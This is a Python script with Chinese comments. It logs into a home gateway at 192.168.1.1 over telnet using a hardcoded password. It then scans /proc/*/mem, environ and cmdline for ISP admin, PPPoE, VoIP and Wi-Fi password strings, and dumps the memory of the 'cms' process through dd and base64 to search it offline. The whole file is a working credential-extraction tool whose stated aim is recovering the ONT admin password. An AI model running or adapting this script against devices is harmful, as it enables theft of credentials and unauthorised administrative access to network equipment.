#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""从 /proc/*/mem 扫明文密码（grep -a 直接读所有 /proc/[0-9]*/mem）"""
import os
import sys
import time
import warnings

with warnings.catch_warnings():
    warnings.simplefilter("ignore", category=DeprecationWarning)
    import telnetlib

HOST = "192.168.1.1"
USR = "user"
PSW = "gdgw9%hb"
TIMEOUT = 15


def read_until(tn, patterns, timeout=TIMEOUT):
    encs = []
    for p in patterns:
        for e in ("ascii", "gbk", "utf-8", "latin1"):
            try:
                encs.append((p.encode(e), e))
            except Exception:
                pass
    encoded = [p for p, _ in encs]
    idx, _, data = tn.expect(encoded, timeout=timeout)
    if idx >= 0:
        _, enc = encs[idx]
        try:
            return data.decode(enc, errors="ignore"), enc
        except Exception:
            return data.decode("latin1", errors="ignore"), "latin1"
    return data.decode("latin1", errors="ignore"), "latin1"


def sh(tn, cmd, timeout=300, enc="ascii"):
    """超长命令执行，收集到提示符为止"""
    tn.write((cmd + "\n").encode("ascii"))
    out_parts = []
    deadline = time.time() + timeout
    last_read = time.time()
    while time.time() < deadline:
        try:
            chunk = tn.read_until(b"XxX_No_PrOmPt_XxX", timeout=0.8)
            if chunk:
                out_parts.append(chunk.decode(enc, errors="ignore"))
                last_read = time.time()
        except Exception:
            pass
        all_out = "".join(out_parts)
        lines = all_out.rstrip().splitlines()
        if lines:
            last = lines[-1].strip()
            if 0 < len(last) < 120 and ("-ash:" not in last) \
               and ("grep:" not in last) and ("dd:" not in last) \
               and (last.rstrip().endswith("$") or last.rstrip().endswith("#") or last.rstrip().endswith(">")):
                # 还需要距离上次读取已经有 0.5s 的停顿，避免只读到提示符中间
                if time.time() - last_read > 0.5:
                    break
        # 如果连续 30 秒没新内容也退出
        if time.time() - last_read > 30:
            break
        time.sleep(0.04)
    return "".join(out_parts)


def strip_cmd_echo(output, cmd):
    lines = output.splitlines()
    i = 0
    while i < len(lines) and lines[i].strip() != cmd.strip():
        i += 1
    if i < len(lines):
        lines = lines[i+1:]
    if lines:
        last = lines[-1].strip()
        if len(last) < 120 and (last.endswith("$") or last.endswith("#") or last.endswith(">")):
            lines = lines[:-1]
    return "\n".join(lines).strip()


def main():
    tn = telnetlib.Telnet(HOST, 23, timeout=TIMEOUT)
    read_until(tn, ["login:", "Login:"])
    tn.write((USR + "\n").encode("ascii"))
    read_until(tn, ["Password:", "password:"])
    tn.write((PSW + "\n").encode("ascii"))
    read_until(tn, ["$", "#", ">"])
    print("[+] Login OK\n")

    # ---- 1) 拿到准确的 PID 列表（ps，不用管道）----
    print("--- 1) ps 拿全 PID ---")
    out = sh(tn, "ps", timeout=20)
    cleaned = strip_cmd_echo(out, "ps")
    print(cleaned[:2000])

    # ---- 2) 所有 /proc/*/cmdline 过滤有名字的进程 ----
    print("\n--- 2) /proc/*/cmdline 列出进程名 (grep 匹配关键字) ---")
    for key in ["webServer", "cms", "sml", "appm", "tr069", "voip", "voice", "netservice", "netapp", "um_appm"]:
        out = sh(tn,
                 f"for p in $(ls /proc); do case $p in ''|*[!0-9]*) continue;; esac; c=$(cat /proc/$p/cmdline 2>/dev/null); case \"$c\" in *{key}*) echo \"[pid=$p] $c\";; esac; done",
                 timeout=30)
        cleaned = strip_cmd_echo(out,
                 f"for p in $(ls /proc); do case $p in ''|*[!0-9]*) continue;; esac; c=$(cat /proc/$p/cmdline 2>/dev/null); case \"$c\" in *{key}*) echo \"[pid=$p] $c\";; esac; done")
        if cleaned:
            print(f"\n  [{key} 相关进程]")
            print("  " + cleaned.replace("\n", "\n  ")[:2000])

    # ---- 3) 直接 grep /proc/*/mem 扫关键字符串（不写 for 循环，直接通配！）----
    # 说明：/proc/[0-9]*/mem 直接展开通配即可
    keywords = [
        "CMCCAdmin", "aucTeleAccountName", "aucTeleAccountPassword",
        "TeleAccountPassword", "TeleAccountName", "UserPassword",
        "AdminPassword", "admin_password", "aucPassword", "PassWd",
        "SIP_AuthPassword", "VoIPPassword", "PPPoEPassword",
        "WPAKey", "PreSharedKey", "Passphrase", "password=\"", "User=\"admin\"",
        "user admin",
    ]
    SAVEDIR = r"r:\frontAndBehind\scripts\get_ont_admin_password"
    all_hits_lines = []
    for kw in keywords:
        print(f"\n--- 3) grep -a -E -n -m 20 '{kw}' /proc/[0-9]*/mem /proc/[0-9]*/environ /proc/[0-9]*/cmdline ---")
        # 加 2>/dev/null 不行（无权限），所以把 stderr 也通过 grep 自己吃掉的方式：不用 2>&1，结果 ash 会把错误打在输出里
        # 用 grep -s (--no-messages) 试试？busybox grep 默认带 -s
        cmd = f"grep -a -s -n -m 20 -i -E '{kw}' /proc/[0-9]*/mem /proc/[0-9]*/environ /proc/[0-9]*/cmdline /proc/[0-9]*/stack /proc/kmsg"
        out = sh(tn, cmd, timeout=180)
        cleaned = strip_cmd_echo(out, cmd)
        # 过滤 "Permission denied" / "No such" / "Input/output"
        meaningful = [l for l in cleaned.splitlines()
                      if l and "Permission denied" not in l
                      and "No such file" not in l
                      and "Input/output" not in l
                      and "Operation not permitted" not in l
                      and "Bad address" not in l
                      and len(l) > 8]
        if meaningful:
            print(f"  !! 关键字 [{kw}] 命中 {len(meaningful)} 行 !!")
            for ml in meaningful[:30]:
                print("  >>>", ml)
                all_hits_lines.append((kw, ml))
        else:
            print("  (无命中)")

    # 保存命中结果
    savepath = os.path.join(SAVEDIR, "proc_mem_grep_hits.txt")
    with open(savepath, "w", encoding="utf-8") as f:
        for kw, line in all_hits_lines:
            f.write(f"[{kw}] {line}\n")
    print(f"\n[+] 命中结果已保存到: {savepath}")

    # ---- 4) 如果上面没命中，就针对 cms/PID=1809 的内存段单独搞（精确偏移读）----
    print("\n--- 4) 针对 cms 进程 (PID=1809)：先读 maps，读所有可映射段前 4MB, base64 dump, Windows离线搜 ---")
    maps_cmd = "cat /proc/1809/maps"
    out = sh(tn, maps_cmd, timeout=30)
    maps = strip_cmd_echo(out, maps_cmd)
    mapspath = os.path.join(SAVEDIR, "proc_1809_cms_maps.txt")
    with open(mapspath, "w", encoding="utf-8") as f:
        f.write(maps)
    print(f"  maps 已保存: {mapspath}")
    print("  前 50 行 maps 预览:")
    for line in maps.splitlines()[:50]:
        print("  " + line)

    # 解析 maps，找可读取的非文件映射或库映射；只取 size<=8MB 的避免太大；每段前 4MB base64 dump
    import re
    SAVEDIR_MEM = os.path.join(SAVEDIR, "proc_1809_cms_mem")
    os.makedirs(SAVEDIR_MEM, exist_ok=True)
    dump_count = 0
    hits_inside = []
    for line in maps.splitlines():
        m = re.match(r"([0-9a-f]+)-([0-9a-f]+)\s+([r\-])([w\-])([x\-])([sp])\s+([0-9a-f]+)\s+([0-9a-f]+):([0-9a-f]+)\s+(\d+)\s*(.*)", line)
        if not m:
            continue
        start, end, r, w, x, p, off, maj, mino, inode, pathname = m.groups()
        if r != "r":
            continue
        start_i = int(start, 16)
        end_i = int(end, 16)
        size = end_i - start_i
        # 只抓 <= 16MB 段，避免 IO 太大；跳过超大段
        if size > 16 * 1024 * 1024:
            continue
        # 跳过纯文件映射但非 heap/stack/anon（避免抓相同 .so N 次）
        if pathname and not any(k in pathname.lower() for k in ["heap", "stack", "[vvar]", "[vdso]", "[vsyscall]", "cms", "appm", "um_", "xgpon"]):
            # 如果是文件映射但 inode=0 或 0 路径也抓
            if inode and int(inode) > 0:
                continue
        # 每段抓最多 4MB（或更少）
        grab = min(size, 4 * 1024 * 1024)
        fname = f"seg_{start}-{end}_off{off}_{p}{r}{w}{x}_{int(inode):06d}_path{pathname[:20].replace('/','_')}.bin"
        # 合法文件名
        fname = "".join(c if c.isalnum() or c in "._-()" else "_" for c in fname)
        outname = os.path.join(SAVEDIR_MEM, fname)
        # 在设备上 dd + base64
        cmd_dd = f"dd if=/proc/1809/mem bs=4096 skip=$(({start_i}/4096)) count=$(({grab}/4096)) 2>&1 | base64 | tr -d ' \\n'"
        # 但 ash 不支持 (()) 这种？退而求其次：直接 cat + head -c
        if False:
            pass
        cmd_cat = (
            f"dd if=/proc/1809/mem bs=1 count={grab} skip={start_i} 2>/tmp/dderr | base64"
        )
        # 不，2>/tmp 可能也没权限。就把 stderr 一起输出，然后我们在 Python 里过滤
        cmd_cat = f"dd if=/proc/1809/mem bs=1 count={grab} skip={start_i} | base64 -w 0"
        try:
            out = sh(tn, cmd_cat, timeout=90)
        except Exception as e:
            print(f"  [seg {start}-{end}] 读取异常: {e}")
            continue
        cleaned_b64 = strip_cmd_echo(out, cmd_cat)
        # 去掉 dd 统计行（xx records in / out；xx bytes copied）
        b64_only_chars = []
        import re as _re
        for ch in cleaned_b64:
            if ch in "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=":
                b64_only_chars.append(ch)
        b64str = "".join(b64_only_chars)
        try:
            import base64 as _b64
            # 修 padding
            while len(b64str) % 4:
                b64str += "="
            raw = _b64.b64decode(b64str)
        except Exception as e:
            print(f"  [seg {start}-{end}] base64 解码失败: {e}, 原始len={len(b64str)}")
            continue
        with open(outname, "wb") as f:
            f.write(raw)
        dump_count += 1
        # 在 raw 里搜关键字 (不读大文件，就扫描前 4MB)
        for kw in keywords:
            idx = raw.find(kw.encode("utf-8"))
            if idx == -1:
                idx = raw.find(kw.encode("ascii", errors="ignore"))
            if idx >= 0:
                start_ctx = max(0, idx - 32)
                end_ctx = min(len(raw), idx + 128)
                ctx = raw[start_ctx:end_ctx].decode("utf-8", errors="replace")
                hits_inside.append((kw, fname, idx, ctx))
                print(f"  🎯 [PID=1809] 段 {start}-{end} 内找到 [{kw}] 偏移 {idx}!")
                print(f"    上下文: {ctx!r}")
        if dump_count % 5 == 0:
            print(f"  进度: 已 dump {dump_count} 段")

    print(f"\n[+] cms 进程内存已 dump {dump_count} 段到: {SAVEDIR_MEM}")
    if hits_inside:
        print("\n🎉🎉 进程内存中直接命中关键字 🎉🎉")
        hitspath = os.path.join(SAVEDIR, "proc_1809_cms_keywords.txt")
        with open(hitspath, "w", encoding="utf-8") as f:
            for kw, fn, idx, ctx in hits_inside:
                line = f"[{kw}] in {fn} @0x{idx:x}:\n  context: {ctx}\n"
                f.write(line + "\n")
                print(line)
        print(f"  保存到: {hitspath}")
    else:
        print("  该进程 dump 段未直接命中，可在 Windows 下用 010 Editor / grep -a 继续搜所有 .bin 文件")
        # 给个 grep 命令
        print(f"  建议命令: cd {SAVEDIR_MEM} && python -c \"import os,re;[print(f.name,f.read().decode('utf8',errors='ignore').find('CMCCAdmin')) for f in [open(p,'rb') for p in [os.path.join('.',x) for x in os.listdir('.') if x.endswith('.bin')]]]\" ")

    tn.close()
    print("\n[*] DONE")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n^C cancelled")
        sys.exit(130)
    except Exception as e:
        import traceback
        traceback.print_exc()
        sys.exit(99)
